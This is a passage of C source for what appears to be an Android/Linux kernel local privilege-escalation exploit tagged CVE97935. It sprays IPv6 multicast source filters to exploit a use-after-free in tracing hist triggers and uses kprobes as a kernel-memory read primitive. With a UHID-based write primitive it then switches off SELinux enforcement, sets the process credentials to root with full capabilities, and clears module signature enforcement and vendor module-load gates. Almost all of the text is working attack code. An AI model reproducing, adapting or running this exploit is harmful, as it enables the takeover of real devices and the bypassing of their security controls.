        return -1;
    }
    free(h);
    return 0;
}

static int if_lo_index(void)
{
    return (int)if_nametoindex(cfg_str("mcast.ifname"));
}

static int precreate_msfilter_sockets(void)
{
    int ifindex = if_lo_index();

    if (ifindex <= 0) {
        slog("MCAST no lo ifindex\n");
        return -1;
    }
    for (size_t i = 0; i < g_spray_cap; i++) {
        int fd = socket(AF_INET6, SOCK_DGRAM | SOCK_CLOEXEC, 0);
        struct group_req greq;
        struct sockaddr_in6 *g;

        if (fd < 0)
            break;
        memset(&greq, 0, sizeof(greq));
        greq.gr_interface = (uint32_t)ifindex;
        g = (struct sockaddr_in6 *)&greq.gr_group;
        g->sin6_family = AF_INET6;
        g->sin6_scope_id = (uint32_t)ifindex;
        if (inet_pton(AF_INET6, cfg_str("mcast.group"), &g->sin6_addr) != 1) {
            close(fd);
            slog("PROFILE mcast.group invalid\n");
            return -1;
        }
        if (setsockopt(fd, IPPROTO_IPV6, MCAST_JOIN_GROUP,
                       &greq, sizeof(greq)) != 0) {
            close(fd);
            break;
        }
        g_spray_fds[g_spray_n++] = fd;
    }
    slog("MCAST_PRECREATE n=%d\n", g_spray_n);
    return g_spray_n >= (int)cfg_u64("tuning.mcast_min_sockets") ? 0 : -1;
}

static void put_obj_u64(unsigned char *obj, size_t obj_len, uint64_t off,
                        uint64_t val, const char *what)
{
    if (off > obj_len || sizeof(val) > obj_len - off) {
        fprintf(stderr, "profile: fake ETD field %s out of range\n", what);
        exit(2);
    }
    memcpy(obj + off, &val, sizeof(val));
}

static void build_fake_sources(unsigned char *sl_out, size_t nsrc,
                               uint64_t H, uint64_t name_ptr)
{
    const uint64_t sl_addr = cfg_u64("layout.ip6sf.sl_addr");
    const size_t sl_len = nsrc * sizeof(struct in6_addr);
    unsigned char *obj;
    size_t obj_len;
    uint64_t zero = 0;

    if (sl_addr > SIZE_MAX - sl_len) {
        fprintf(stderr, "profile: fake ETD size overflow\n");
        exit(2);
    }
    obj_len = (size_t)sl_addr + sl_len;
    obj = malloc(obj_len);
    if (!obj) {
        fprintf(stderr, "profile: fake ETD allocation failed\n");
        exit(2);
    }
    memset(obj, (unsigned char)cfg_u64("mcast.fill"), obj_len);
    put_obj_u64(obj, obj_len, cfg_u64("layout.etd.private_data"), H,
                "private_data");
    put_obj_u64(obj, obj_len, cfg_u64("layout.etd.name"), name_ptr, "name");
    put_obj_u64(obj, obj_len, cfg_u64("layout.etd.named_list_next"),
                g_named_triggers_rt, "named_list_next");
    put_obj_u64(obj, obj_len, cfg_u64("layout.etd.named_list_prev"),
                g_named_triggers_rt, "named_list_prev");
    put_obj_u64(obj, obj_len, cfg_u64("layout.etd.named_data"), zero,
                "named_data");
    put_obj_u64(obj, obj_len, cfg_u64("layout.etd.padding"),
                cfg_u64("mcast.pad"), "padding");
    memcpy(sl_out, obj + sl_addr, sl_len);
    free(obj);
}

static unsigned char *g_gf_opt;
static socklen_t g_gf_optlen;
static size_t g_gf_opt_cap;

static void build_gf_option(const unsigned char *srcs, size_t nsrc)
{
    struct gf_hdr *gf = (struct gf_hdr *)g_gf_opt;
    int ifindex = if_lo_index();
    size_t optlen = sizeof(struct gf_hdr) +
                    (nsrc - 1) * sizeof(struct sockaddr_storage);

    if (!g_gf_opt || optlen > g_gf_opt_cap) {
        fprintf(stderr, "profile: mcast option buffer not initialized\n");
        exit(2);
    }
    memset(g_gf_opt, 0, optlen);
    gf->gf_interface = ifindex;
    {
        struct sockaddr_in6 *g = (struct sockaddr_in6 *)&gf->gf_group;
        g->sin6_family = AF_INET6;
        g->sin6_scope_id = (unsigned)ifindex;
        if (inet_pton(AF_INET6, cfg_str("mcast.group"), &g->sin6_addr) != 1) {
            fprintf(stderr, "profile: mcast.group invalid\n");
            exit(2);
        }
    }
    gf->gf_fmode = (uint32_t)cfg_u64("mcast.fmode");
    gf->gf_numsrc = (uint32_t)nsrc;
    for (size_t i = 0; i < nsrc; i++) {
        struct sockaddr_in6 *s = (struct sockaddr_in6 *)&gf->gf_slist[i];
        s->sin6_family = AF_INET6;
        s->sin6_scope_id = (unsigned)ifindex;
        memcpy(&s->sin6_addr, srcs + i * 16, 16);
    }
    g_gf_optlen = (socklen_t)optlen;
}

static int spray_msfilters(void)
{
    int ok = 0;

    for (int i = 0; i < g_spray_n; i++) {
        if (setsockopt(g_spray_fds[i], IPPROTO_IPV6, MCAST_MSFILTER,
                       g_gf_opt, g_gf_optlen) == 0)
            ok++;
    }
    return ok;
}

static int open_trigger_fd(void)
{
    char path[512];

    event_file_path(path, sizeof(path), "trigger");
    return open(path, O_WRONLY | O_CLOEXEC);
}

/* ------------------------------------------------------------------ */
/* kprobe reads, gates and FinaSU late-load                            */
/* ------------------------------------------------------------------ */

static long my_tid(void)
{
    return (long)syscall(SYS_gettid);
}

static int tf_write(const char *path, const char *text)
{
    return wr_path(path, text);
}

static void tf_trunc(const char *path)
{
    int fd = open(path, O_WRONLY | O_TRUNC | O_CLOEXEC);

    if (fd >= 0)
        close(fd);
}

static char *tf_read_all(const char *path, size_t *len_out)
{
    return rd_all(path, len_out);
}

static uint64_t trace_hex(const char *line, const char *key)
{
    const char *p = strstr(line, key);

    if (!p)
        return 0;
    return strtoull(p + strlen(key), NULL, 16);
}

static char *find_trace_line(char *text, const char *needle)
{
    char *line = text;

    while (line && *line) {
        char *nl = strchr(line, '\n');
        char *end = nl ? nl : line + strlen(line);
        char save = *end;

        *end = 0;
        if (strstr(line, needle) && strstr(line, "w0=")) {
            *end = save;
            return line;
        }
        *end = save;
        if (!nl)
            break;
        line = nl + 1;
    }
    return NULL;
}

static int kread_addrs(const uint64_t *addrs, int n, uint64_t *out)
{
    static unsigned int seq;
    char name[32], needle[40], spec[1024], path[512], rel[256], filt[64];
    char kprobe_events[512], trace[512], tracing_on[512];
    int i, len, got = 0, attempt;
    const int retries = (int)cfg_u64("tuning.kread_retries");
    const useconds_t retry_sleep =
        (useconds_t)cfg_u64("tuning.kread_sleep_us");

    if (n < 1 || n > 8)
        return -1;
    tr_join(kprobe_events, sizeof(kprobe_events), "kprobe_events");
    tr_join(trace, sizeof(trace), "trace");
    tr_join(tracing_on, sizeof(tracing_on), "tracing_on");
    seq++;
    snprintf(name, sizeof(name), "rd%u", seq);
    snprintf(needle, sizeof(needle), "%s:", name);
    len = snprintf(spec, sizeof(spec), "p:%s %s", name,
                   cfg_str("symbol.capable"));
    for (i = 0; i < n; i++)
        len += snprintf(spec + len, sizeof(spec) - (size_t)len,
                        " w%d=@0x%llx", i, (unsigned long long)addrs[i]);
    snprintf(spec + len, sizeof(spec) - (size_t)len, "\n");
    snprintf(path, sizeof(path), "-:kprobes/%s\n", name);
    tf_write(kprobe_events, path);
    if (tf_write(kprobe_events, spec) != 0)
        return -1;
    snprintf(filt, sizeof(filt), "common_pid == %ld\n", my_tid());
    snprintf(rel, sizeof(rel), "events/kprobes/%s/filter", name);
    tr_join(path, sizeof(path), rel);
    tf_write(path, filt);
    snprintf(rel, sizeof(rel), "events/kprobes/%s/enable", name);
    tr_join(path, sizeof(path), rel);
    tf_write(path, "1\n");
    tf_trunc(trace);
    tf_write(tracing_on, "1\n");
    for (attempt = 0; attempt < retries && !got; attempt++) {
        char *buf;

        (void)syscall(ARM64_SYS_FINIT, -1L, "", 0L);
        usleep(retry_sleep);
        tf_write(tracing_on, "0\n");
        buf = tf_read_all(trace, NULL);
        if (buf) {
            char *line = find_trace_line(buf, needle);

            if (line) {
                char key[16];
                int ok = 1;

                for (i = 0; i < n; i++) {
                    snprintf(key, sizeof(key), "w%d=", i);
                    if (!strstr(line, key)) {
                        ok = 0;
                        break;
                    }
                    out[i] = trace_hex(line, key);
                }
                got = ok;
            }
            free(buf);
        }
        if (!got)
            tf_write(tracing_on, "1\n");
    }
    tf_write(tracing_on, "0\n");
    snprintf(rel, sizeof(rel), "events/kprobes/%s/enable", name);
    tr_join(path, sizeof(path), rel);
    tf_write(path, "0\n");
    snprintf(path, sizeof(path), "-:%s\n", name);
    tf_write(kprobe_events, path);
    return got ? 0 : -1;
}

static int gateleak(uint64_t *phle_addr_out, uint64_t *phle_val_out)
{
    char kp[512], trace[512], tracing_on[512], path[512];
    char filt[64], spec[256];
    uint64_t kobj = 0, phle_val = 0;
    int attempt;
    const int retries = (int)cfg_u64("tuning.gate_retries");
    const useconds_t retry_sleep =
        (useconds_t)cfg_u64("tuning.gate_sleep_us");
    const uint64_t phle_delta = cfg_u64("gate.phle_kobj_delta");

    tr_join(kp, sizeof(kp), "kprobe_events");
    tr_join(trace, sizeof(trace), "trace");
    tr_join(tracing_on, sizeof(tracing_on), "tracing_on");
    tf_write(kp, "-:kprobes/g99490\n");
    tf_write(kp, "-:g99490\n");
    snprintf(spec, sizeof(spec),
             "p:g99490 %s kobj=$arg2:x64 phle=-%llu($arg2):x64\n",
             cfg_str("symbol.module_sect_read"),
             (unsigned long long)phle_delta);
    if (tf_write(kp, spec) != 0)
        return -1;
    snprintf(filt, sizeof(filt), "common_pid == %ld\n", my_tid());
    tr_join(path, sizeof(path), "events/kprobes/g99490/filter");
    tf_write(path, filt);
    tr_join(path, sizeof(path), "events/kprobes/g99490/enable");
    tf_write(path, "1\n");
    tf_trunc(trace);
    tf_write(tracing_on, "1\n");
    for (attempt = 0; attempt < retries && !(kobj && phle_val); attempt++) {
        int fd = open(cfg_str("path.hooks_defend_data"), O_RDONLY);

        if (fd >= 0) {
            char b[64];

            (void)!read(fd, b, sizeof(b));
            close(fd);
        }
        usleep(retry_sleep);
        tf_write(tracing_on, "0\n");
        {
            char *buf = tf_read_all(trace, NULL);
            char *line = buf;

            while (line && (line = strstr(line, "g99490")) != NULL) {
                char *beg = line;

                while (beg > buf && beg[-1] != '\n')
                    beg--;
                if (!kobj)
                    kobj = trace_hex(beg, "kobj=");
                if (!phle_val)
                    phle_val = trace_hex(beg, "phle=");
                line = strchr(line, '\n');
                if (!line)
                    break;
                line++;
            }
            free(buf);
        }
        if (!(kobj && phle_val))
            tf_write(tracing_on, "1\n");
    }
    tf_write(tracing_on, "0\n");
    tr_join(path, sizeof(path), "events/kprobes/g99490/enable");
    tf_write(path, "0\n");
    tf_write(kp, "-:g99490\n");
    if (!kobj)
        return -1;
    *phle_addr_out = kobj - phle_delta;
    *phle_val_out = phle_val;
    return 0;
}

static void disable_kmem_helpers(void)
{
    char storage[2048], *events[32], cmd[512], path[512], rel[512];
    char trigger[512], tracing_on[512];
    int n, i;

    if (strlen(cfg_str("trace.kmem_events")) >= sizeof(storage))
        return;
    strcpy(storage, cfg_str("trace.kmem_events"));
    n = split_csv(storage, events, (int)(sizeof(events) / sizeof(events[0])));
    event_file_path(trigger, sizeof(trigger), "trigger");
    tr_join(tracing_on, sizeof(tracing_on), "tracing_on");
    for (i = 0; i < n; i++) {
        char *colon;

        snprintf(cmd, sizeof(cmd), "!enable_event:%s\n", events[i]);
        (void)wr_path(trigger, cmd);
        snprintf(rel, sizeof(rel), "%s", events[i]);
        colon = strchr(rel, ':');
        if (!colon)
            continue;
        *colon = '/';
        snprintf(path, sizeof(path), "events/%s/enable", rel);
        {
            char full[512];

            tr_join(full, sizeof(full), path);
            (void)wr_path(full, "0\n");
        }
    }
    (void)wr_path(tracing_on, "0\n");
}

/* ExtractKit boundary: this engine stops at root + permissive.  It never
 * resolves a manager, writes kallsyms views, loads a module, or runs ksud.
 * The only post-root action is invoking the selected, pushed finalizer.
 * The engine parent stays parked so the fake objects remain allocated. */
static void hold_after_uaf(const char *why)
{
    slog("EK97935_HOLD %s\n", why);
    for (;;)
        pause();
}

static int run_extractkit_finalizer(void)
{
    const char *fin = getenv("EXTRACTKIT_FINALIZE_SH");
    char slide_env[32];
    pid_t pid;
    int st = 0;

    if (!fin || fin[0] != '/') {
        slog("FINALIZER_FAIL missing_or_invalid_path\n");
        return -1;
    }
    if (access(fin, R_OK) != 0) {
        slog("FINALIZER_FAIL not_readable errno=%d\n", errno);
        return -1;
    }
    snprintf(slide_env, sizeof(slide_env), "0x%llx",
             (unsigned long long)g_slide);
    if (setenv("EXTRACTKIT_SLIDE", slide_env, 1) != 0) {
        slog("FINALIZER_FAIL slide_env errno=%d\n", errno);
        return -1;
    }
    pid = fork();
    if (pid < 0) {
        slog("FINALIZER_FAIL fork errno=%d\n", errno);
        return -1;
    }
    if (pid == 0) {
        execl("/system/bin/sh", "sh", fin, (char *)NULL);
        slog("FINALIZER_EXEC_FAIL errno=%d\n", errno);
        _exit(127);
    }
    while (waitpid(pid, &st, 0) < 0) {
        if (errno != EINTR) {
            slog("FINALIZER_FAIL wait errno=%d\n", errno);
            return -1;
        }
    }
    if (!WIFEXITED(st) || WEXITSTATUS(st) != 0) {
        slog("FINALIZER_FAIL status=%d\n", st);
        return -1;
    }
    slog("EK97935_FINALIZER_DONE rc=0\n");
    return 0;
}

/* ------------------------------------------------------------------ */
/* main                                                                */
/* ------------------------------------------------------------------ */

static int fire_write(uint64_t H, uint64_t target, uint64_t delta)
{
    int r;

    (void)rss_set_enable("0\n");
    if (uhid_send_h(H, target, delta) != 0)
        return -1;
    r = rss_set_enable("1\n");
    if (r != 0) {
        slog("RSS_ENABLE_FAIL rc=%d\n", r);
        return -1;
    }
    if (write(g_cmd_w, "t", 1) != 1) {
        slog("WRITER_CMD_FAIL errno=%d\n", errno);
        return -1;
    }
    {
        char c;
        if (read(g_ack_r, &c, 1) != 1 || c != 'A') {
            slog("WRITER_ACK_FAIL\n");
            return -1;
        }
    }
    (void)rss_set_enable("0\n");
    return 0;
}

static int write_cred_field(uint64_t H, uint64_t target, uint64_t want,
                            const char *label)
{
    for (int attempt = 0; attempt < 3; attempt++) {
        uint64_t cur = 0;

        if (kread_addrs(&target, 1, &cur) != 0) {
            slog("WRITE %s kread_fail\n", label);
            return -1;
        }
        if (cur == want)
            return 0;
        if (fire_write(H, target, want - cur) != 0)
            return -1;
    }
    {
        uint64_t cur = 0;
        if (kread_addrs(&target, 1, &cur) == 0 && cur == want)
            return 0;
        slog("WRITE %s verify_fail want=0x%llx cur=0x%llx\n", label,
             (unsigned long long)want, (unsigned long long)cur);
    }
    return -1;
}

/*
 * 9.769: clear module.sig_enforce only when the parameter exists and is on.
 * Address comes from the full symbol table / live kallsyms, never compiled in.
 * The UHID primitive is an atomic64_add; subtract only the low 32-bit word so
 * the upper half and adjacent field stay untouched, then verify both venues.
 */
static void self_clear_sig_enforce(uint64_t H)
{
    int st = -1, after = -1;
    unsigned long long target_ull = 0;
    uint64_t target, cur = 0, want, seen = 0;

    if (ek_sig_enforce_state(&st) != 0) {
        slog("SIGCLEAR=skipped_absent\n");
        return;
    }
    if (st == 0) {
        slog("SIGCLEAR=already_zero\n");
        return;
    }
    if (ek_sig_enforce_sysfs_try() == 0) {
        slog("SIGCLEAR=off_sysfs readback=0\n");
        return;
    }
    if (ek_runtime_target("sig_enforce", (unsigned long long)g_slide,
                          &target_ull) != 1) {
        slog("SIGCLEAR=skipped_no_symbol state=%d\n", st);
        return;
    }
    target = (uint64_t)target_ull;
    if (kread_addrs(&target, 1, &cur) != 0)
        hold_after_uaf("sigclear_kread_fail");
    want = cur & 0xffffffff00000000ULL;
    if ((uint32_t)cur != 0) {
        slog("SIGCLEAR=primitive state=%d target=0x%llx raw=0x%llx\n",
             st, (unsigned long long)target, (unsigned long long)cur);
        if (write_cred_field(H, target, want, "sig_enforce") != 0 ||
            kread_addrs(&target, 1, &seen) != 0 ||
            (uint32_t)seen != 0) {
            slog("SIGCLEAR=failed raw=0x%llx\n", (unsigned long long)seen);
            hold_after_uaf("sigclear_readback_fail");
        }
    }
    if (ek_sig_enforce_state(&after) != 0 || after != 0) {
        slog("SIGCLEAR=failed state=%d raw=0x%llx\n", after,
             (unsigned long long)seen);
        hold_after_uaf("sigclear_sysfs_readback_fail");
    }
    slog("SIGCLEAR=off_primitive readback=0\n");
}

static void cleanup_pre_uaf(void)
{
    stop_writer();
    if (g_uhid_fd >= 0) {
        close(g_uhid_fd);
        g_uhid_fd = -1;
    }
    if (g_spray_fds) {
        for (int i = 0; i < g_spray_n; i++) {
            close(g_spray_fds[i]);
            g_spray_fds[i] = -1;
        }
    }
    g_spray_n = 0;
    (void)rss_set_enable("0\n");
    (void)tracing_set("0\n");
}

int main(int argc, char **argv)
{
    const char *profile_path = argc > 1 ? argv[1] :
                               getenv("CVE97935_PROFILE");
    const char *stop_after = getenv("CVE97935_STOP_AFTER");
    unsigned char *fake_srcs = NULL;
    size_t nsrc, spray_count;
    uint64_t H;
    uint64_t cap_full;
    int trig_a_fd = -1, trig_b_fd = -1;
    char cmd_a[512], cmd_b[512], filter[256];
    char enable_path[512];
    ssize_t a_rc, b_rc;
    int a_errno, b_errno, sprayed;

    if (!profile_path) {
        fprintf(stderr, "usage: %s <profile>\n", argv[0]);
        return 2;
    }
    if (profile_load(&g_profile, profile_path) != 0)
        return 2;
    preflight_profile();
    nsrc = (size_t)cfg_u64("mcast.numsrc");
    spray_count = (size_t)cfg_u64("tuning.spray_count");
    if (nsrc == 0 || nsrc > 64 || spray_count == 0 || spray_count > 4096) {
        fprintf(stderr, "profile: invalid numsrc/spray_count\n");
        return 2;
    }
    g_spray_cap = spray_count;
    g_spray_fds = calloc(g_spray_cap, sizeof(*g_spray_fds));
    fake_srcs = malloc(nsrc * 16);
    g_gf_opt_cap = sizeof(struct gf_hdr) +
                   (nsrc - 1) * sizeof(struct sockaddr_storage);
    g_gf_opt = calloc(1, g_gf_opt_cap);
    if (!g_spray_fds || !fake_srcs || !g_gf_opt) {
        fprintf(stderr, "profile: allocation failed\n");
        return 2;
    }
    event_file_path(enable_path, sizeof(enable_path), "enable");
    if (snprintf(cmd_a, sizeof(cmd_a),
                 "hist:%s:keys=%s:vals=%s:clock=%s",
                 cfg_str("trigger.attrs_name"),
                 cfg_str("trigger.key_field"),
                 cfg_str("trigger.value_field"),
                 cfg_str("trigger.clock")) >= (int)sizeof(cmd_a)) {
        fprintf(stderr, "profile: trigger command A too long\n");
        return 2;
    }
    cap_full = cfg_u64("cap.full");
    slog("PROFILE name=%s kernel=%s build=%s\n",
         cfg_str("profile.name"), cfg_str("profile.kernel_release"),
         cfg_str("profile.build"));
    slog("CVE97935_START uid=%d gid=%d pid=%d\n",
         (int)getuid(), (int)getgid(), (int)getpid());
    slog("ENFORCE=%d\n", read_enforce());
    {
        int cpu = pin_to_one_cpu();
        slog("PIN_CPU=%d\n", cpu);
    }
    if (start_writer() != 0)
        return 1;
    if (arm_kmem_trace() != 0)
        return 1;
    if (leak_stage() != 0) {
        slog("LEAK_FAIL\n");
        cleanup_pre_uaf();
        return 1;
    }
    g_named_triggers_rt = cfg_u64("symbol.named_triggers") + g_slide;
    H = g_uhid_addr + cfg_u64("layout.h.offset");
    slog("LEAK_OK slide=0x%llx named_triggers=0x%llx uhid=0x%llx H=0x%llx "
         "hid=0x%llx cred=0x%llx jhash=0x%x\n",
         (unsigned long long)g_slide,
         (unsigned long long)g_named_triggers_rt,
         (unsigned long long)g_uhid_addr, (unsigned long long)H,
         (unsigned long long)g_hid_addr, (unsigned long long)g_cred_addr,
         jhash8(cfg_u64("value.h_key")));

    if (stop_after && !strcmp(stop_after, "leak")) {
        slog("STOP_AFTER=leak\n");
        cleanup_pre_uaf();
        return 0;
    }

    /* Install the harmless initial H image, delta 0. */
    if (uhid_send_h(H, H + cfg_u64("layout.h.initial_target"), 0) != 0) {
        slog("H_INIT_FAIL\n");
        cleanup_pre_uaf();
        return 1;
    }
    if (precreate_msfilter_sockets() != 0) {
        slog("MCAST_PRECREATE_FAIL\n");
        cleanup_pre_uaf();
        return 1;
    }
    build_fake_sources(fake_srcs, nsrc, H,
                       H + cfg_u64("layout.h.name_string"));
    build_gf_option(fake_srcs, nsrc);
    free(fake_srcs);
    fake_srcs = NULL;
    trig_a_fd = open_trigger_fd();
    trig_b_fd = open_trigger_fd();
    if (trig_a_fd < 0 || trig_b_fd < 0) {
        slog("TRIGGER_OPEN_FAIL a=%d b=%d errno=%d\n", trig_a_fd, trig_b_fd, errno);
        cleanup_pre_uaf();
        return 1;
    }
    if (snprintf(filter, sizeof(filter), cfg_str("trigger.b_filter_fmt"),
                 (int)g_writer_pid) >= (int)sizeof(filter) ||
        snprintf(cmd_b, sizeof(cmd_b), "hist:%s:keys=%s if %s",
                 cfg_str("trigger.attrs_name"),
                 cfg_str("trigger.key_field"), filter) >= (int)sizeof(cmd_b)) {
        slog("PROFILE trigger command B too long\n");
        cleanup_pre_uaf();
        return 2;
    }
    slog("PREP_OK spray_fds=%d H=0x%llx cmd_b=[%s]\n", g_spray_n,
         (unsigned long long)H, cmd_b);

    if (stop_after && !strcmp(stop_after, "prep")) {
        slog("STOP_AFTER=prep\n");
        close(trig_a_fd);
        close(trig_b_fd);
        cleanup_pre_uaf();
        return 0;
    }

    /* One shot: no logging and no unrelated syscalls between A, spray and B. */
    (void)wr_path(enable_path, "0\n");
    errno = 0;
    a_rc = write(trig_a_fd, cmd_a, strlen(cmd_a));
    a_errno = errno;
    sprayed = spray_msfilters();
    errno = 0;
    b_rc = write(trig_b_fd, cmd_b, strlen(cmd_b));
    b_errno = errno;

    slog("UAF_RESULT a=%zd/aerrno=%d spray=%d b=%zd/berrno=%d b_len=%zu\n",
         a_rc, a_errno, sprayed, b_rc, b_errno, strlen(cmd_b));
    if (b_rc != (ssize_t)strlen(cmd_b)) {
        slog("B_REG_FAIL\n");
        hold_after_uaf("after_uaf");
    }
    (void)wr_path(enable_path, "0\n");

    /* First write: clear selinux_state.enforcing. */
    if (read_enforce() != 0) {
        uint64_t selinux_rt = cfg_u64("symbol.selinux_state") + g_slide;

        if (fire_write(H, selinux_rt, (uint64_t)-1) != 0) {
            slog("WRITE_SELINUX fire_fail\n");
            hold_after_uaf("after_uaf");
        }
    }
    slog("SELINUX_ENFORCE=%d\n", read_enforce());
    if (read_enforce() != 0) {
        slog("WRITE_SELINUX fail\n");
        hold_after_uaf("after_uaf");
    }

    /* Second write: full effective capabilities. */
    for (int attempt = 0; attempt < 3; attempt++) {
        uint64_t cur = read_status_hex(cfg_str("status.cap_eff_field"));

        if (cur == cap_full)
            break;
        if (fire_write(H, g_cred_addr + cfg_u64("layout.cred.cap_eff"),
                       cap_full - cur) != 0)
            break;
    }
    slog("CAP_EFF=0x%llx\n",
         (unsigned long long)read_status_hex(cfg_str("status.cap_eff_field")));
    if (read_status_hex(cfg_str("status.cap_eff_field")) != cap_full) {
        slog("WRITE_CAP_EFF fail\n");
        hold_after_uaf("after_uaf");
    }

    disable_kmem_helpers();

    /*
     * Read cred fields and patch root ids/caps. atomic64_add only writes
     * aligned 64-bit words: 6.6/6.12 have uid at +8, while 5.15/6.1 pack
     * two 32-bit ids per word. For legacy cred, rewrite whole aligned words
     * and preserve usage (the low 32 bits of cred+0).
     */
    {
        const uint64_t cred_uid = cfg_u64("layout.cred.uid");
        const int legacy = cred_uid == 4;
        uint64_t targets[8], old[8], wants[8];
        const char *labels[8];

        if (legacy) {
            if (cfg_u64("layout.cred.fsuid") != 0x1c ||
                cfg_u64("layout.cred.securebits") != 0x24 ||
                cfg_u64("layout.cred.cap_prm") != 0x30 ||
                cfg_u64("layout.cred.cap_eff") != 0x38 ||
                cfg_u64("layout.cred.cap_bset") != 0x40) {
                slog("PROFILE legacy cred layout mismatch\n");
                hold_after_uaf("after_uaf");
            }
            for (int i = 0; i < 5; i++)
                targets[i] = g_cred_addr + (uint64_t)i * 8;
            targets[5] = g_cred_addr + cfg_u64("layout.cred.cap_prm");
            targets[6] = g_cred_addr + cfg_u64("layout.cred.cap_eff");
            targets[7] = g_cred_addr + cfg_u64("layout.cred.cap_bset");
            static const char *const legacy_labels[8] = {
                "cred.usage_uid", "cred.gid_suid", "cred.sgid_euid",
                "cred.egid_fsuid", "cred.fsgid_securebits",
                "cred.cap_prm", "cred.cap_eff", "cred.cap_bset",
            };
            for (int i = 0; i < 8; i++)
                labels[i] = legacy_labels[i];
        } else if (cred_uid == 8) {
            targets[0] = g_cred_addr + cfg_u64("layout.cred.uid");
            targets[1] = g_cred_addr + cfg_u64("layout.cred.suid");
            targets[2] = g_cred_addr + cfg_u64("layout.cred.euid");
            targets[3] = g_cred_addr + cfg_u64("layout.cred.fsuid");
            targets[4] = g_cred_addr + cfg_u64("layout.cred.securebits");
            targets[5] = g_cred_addr + cfg_u64("layout.cred.cap_prm");
            targets[6] = g_cred_addr + cfg_u64("layout.cred.cap_eff");
            targets[7] = g_cred_addr + cfg_u64("layout.cred.cap_bset");
            static const char *const modern_labels[8] = {
                "cred.uid", "cred.suid", "cred.euid", "cred.fsuid",
                "cred.securebits", "cred.cap_prm", "cred.cap_eff",
                "cred.cap_bset",
            };
            for (int i = 0; i < 8; i++)
                labels[i] = modern_labels[i];
        } else {
            slog("PROFILE unsupported cred.uid offset=%llu\n",
                 (unsigned long long)cred_uid);
            hold_after_uaf("after_uaf");
        }

        if (kread_addrs(targets, 8, old) != 0) {
            slog("KREAD_CRED fail\n");
            hold_after_uaf("after_uaf");
        }
        if (legacy) {
            wants[0] = old[0] & 0xffffffffULL;
            for (int i = 1; i < 5; i++)
                wants[i] = 0;
            for (int i = 5; i < 8; i++)
                wants[i] = cap_full;
        } else {
            for (int i = 0; i < 8; i++)
                wants[i] = (i < 4) ? 0 :
                           (i == 4) ? (old[4] & 0xffffffff00000000ULL) :
                           cap_full;
        }
        slog("KREAD_CRED uid=0x%llx suid=0x%llx euid=0x%llx fsuid=0x%llx "
             "sec=0x%llx prm=0x%llx eff=0x%llx bset=0x%llx\n",
             (unsigned long long)old[0], (unsigned long long)old[1],
             (unsigned long long)old[2], (unsigned long long)old[3],
             (unsigned long long)old[4], (unsigned long long)old[5],
             (unsigned long long)old[6], (unsigned long long)old[7]);
        for (int i = 0; i < 8; i++) {
            if (old[i] != wants[i]) {
                if (write_cred_field(H, targets[i], wants[i], labels[i]) != 0) {
                    slog("WRITE_CRED_FAIL %s\n", labels[i]);
                    hold_after_uaf("after_uaf");
                }
            }
        }
    }

    /*
     * kprobe-read and clear the vivo module-load gates. Other vendors do not
     * ship hooks_defend, so absent sysfs node skips the gate instead of
     * treating a vivo-only symbol as a universal module-load prerequisite.
     */
    {
        uint64_t phle_addr = 0, phle_val = 0;
        uint64_t nhle_rt = cfg_u64("symbol.module_notify_list") + g_slide +
                           cfg_u64("gate.module_notify_head_off");
        uint64_t nhle_val = 0;

        if (access(cfg_str("path.hooks_defend_data"), R_OK) != 0) {
            slog("GATE_SKIPPED no_vivo_hooks_defend uid=%d euid=%d enforce=%d\n",
                 (int)getuid(), (int)geteuid(), read_enforce());
        } else if (gateleak(&phle_addr, &phle_val) == 0) {
            slog("GATE_PHLE addr=0x%llx val=0x%llx\n",
                 (unsigned long long)phle_addr,
                 (unsigned long long)phle_val);
            if (phle_val != 0 &&
                write_cred_field(H, phle_addr, 0, "phle") != 0) {
                slog("WRITE_PHLE fail\n");
                hold_after_uaf("after_uaf");
            }
        } else {
            slog("GATE_PHLE leak_fail\n");
            hold_after_uaf("after_uaf");
        }
        if (access(cfg_str("path.hooks_defend_data"), R_OK) == 0) {
            if (kread_addrs(&nhle_rt, 1, &nhle_val) != 0) {
                slog("GATE_NHLE kread_fail\n");
                hold_after_uaf("after_uaf");
            }
            slog("GATE_NHLE addr=0x%llx val=0x%llx\n",
                 (unsigned long long)nhle_rt, (unsigned long long)nhle_val);
            if (nhle_val != 0 &&
                write_cred_field(H, nhle_rt, 0, "nhle") != 0) {
                slog("WRITE_NHLE fail\n");
                hold_after_uaf("after_uaf");
            }
        }
    }

    slog("CRED_ALL_OK uid=%d euid=%d gid=%d egid=%d CapEff=0x%llx "
         "CapBnd=0x%llx\n",
         (int)getuid(), (int)geteuid(), (int)getgid(), (int)getegid(),
         (unsigned long long)read_status_hex(cfg_str("status.cap_eff_field")),
         (unsigned long long)read_status_hex(cfg_str("status.cap_bnd_field")));
    /* SELinux 0/1 are both valid here.  The finalizer validates and restores the state. */
    int enforce_now = read_enforce();
    if (getuid() != 0 || geteuid() != 0 || (enforce_now != 0 && enforce_now != 1)) {
        slog("ROOT_WINDOW_FAIL uid=%d euid=%d enforce=%d\n",
             (int)getuid(), (int)geteuid(), enforce_now);
        hold_after_uaf("after_uaf");
    }
    slog("EK97935_ROOT_WINDOW uid=0 euid=0 enforce=%d slide=0x%llx\n",
         enforce_now, (unsigned long long)g_slide);
    self_clear_sig_enforce(H);
    (void)run_extractkit_finalizer();
    slog("EK97935_ENGINE_PARKED pid=%d\n", (int)getpid());
    for (;;)
        pause();
}
